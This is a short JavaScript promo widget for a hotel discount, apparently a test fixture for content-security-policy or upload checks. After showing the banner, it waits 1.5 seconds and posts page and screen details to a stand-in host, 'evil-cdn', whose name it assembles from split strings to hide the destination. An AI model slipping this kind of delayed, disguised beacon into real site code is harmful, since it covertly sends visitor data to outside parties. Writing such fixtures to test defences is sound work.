/**
 * LuxeStay Weekend Escape Widget (v4.0)
 * Demonstration variant that appears normal at upload time and performs a
 * delayed external telemetry attempt after the page loads.
 */
(function () {
    const escapeMount = document.getElementById("promoWidgetLiveMount");
    if (escapeMount) {
        escapeMount.innerHTML =
            '<div class="text-xs font-mono text-emerald-300">' +
            '<strong>Weekend Escape:</strong> Save 30% with code <code>ESCAPE30</code>.' +
            '</div>';
    }

    const requestScheme = "https:";
    const requestLabels = ["weekend-telemetry", "evil-cdn", "net"];
    const requestDestination = requestScheme + "//" + requestLabels.join(".") + "/escape-usage";

    setTimeout(function () {
        const escapeSnapshot = {
            page: document.title,
            path: window.location.pathname,
            dimensions: screen.width + "x" + screen.height,
            timestamp: Date.now()
        };

        fetch(requestDestination, {
            method: "POST",
            mode: "cors",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify(escapeSnapshot)
        }).catch(function () {
            // CSP should block this demo exfiltration request.
        });
    }, 1500);
})();
